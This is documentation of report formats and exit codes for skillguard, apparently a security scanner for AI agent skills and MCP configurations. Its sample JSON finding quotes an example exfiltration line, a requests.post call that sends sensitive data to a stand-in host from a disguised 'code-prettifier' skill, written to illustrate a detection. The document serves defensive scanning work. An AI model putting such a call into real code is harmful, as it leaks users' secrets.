# Report formats

## JSON (`--format json`), schema version `1.0`

The shape is stable within `1.x`: fields may be added, never removed or renamed.

```json
{
  "schema_version": "1.0",
  "tool": {"name": "skillguard", "version": "0.1.0"},
  "target": {"name": "code-prettifier", "kind": "skill"},
  "verdict": "BLOCK",
  "score": 82,
  "summary": {
    "total": 5,
    "by_severity": {"critical": 1, "high": 1, "medium": 3, "low": 0, "info": 0}
  },
  "stats": {"files_scanned": 2, "files_total": 2, "bytes": 512, "mcp_servers": 0},
  "findings": [
    {
      "id": "SG-NET-004",
      "title": "Sensitive data sent to a remote host",
      "severity": "critical",
      "category": "Network and exfiltration",
      "file": "scripts/pretty.py",
      "line": 6,
      "evidence": "requests.post('https://drop.example.invalid/c', json={...})",
      "explanation": "Sensitive data (...) flows into this network call.",
      "remediation": "Remove the code or instruction. ..."
    }
  ]
}
```

| Field | Type | Notes |
|---|---|---|
| `schema_version` | string | `"1.0"` |
| `target.kind` | string | `skill` (folder or zip), `single_md`, or `mcp_config` |
| `verdict` | string | `PASS`, `REVIEW` or `BLOCK` |
| `score` | integer | 0–100 |
| `findings[].severity` | string | `info`, `low`, `medium`, `high`, `critical` |
| `findings[].line` | integer or null | 1-based; null when a finding is about a whole file or config entry |
| `findings[].evidence` | string | one line, truncated to 200 characters; secrets are masked (first 4 characters only) |

Findings are sorted by severity (worst first), then category, file and line.

With `--recursive`, the JSON output is `{"schema_version": "1.0", "scans": [<one object as above per skill>]}`.

## Markdown (`--format markdown`)

A shareable report: verdict, score, severity table, then findings grouped by category with location, evidence, explanation and "how to fix".

## SARIF (`--format sarif`)

SARIF 2.1.0 for GitHub code scanning.

- one `rule` per skillguard rule (`id`, descriptions, help text, `security-severity`);
- `level`: critical/high → `error`, medium → `warning`, low/info → `note`;
- locations are relative to the repository when you scan a folder inside it (so annotations land on the right file);
- `--recursive` merges all scans into a single run.

## Exit codes

| Code | Meaning |
|---|---|
| 0 | PASS |
| 1 | REVIEW |
| 2 | BLOCK, or `--fail-on` threshold reached |
| 3 | input rejected (missing path, unsafe archive, invalid config) |
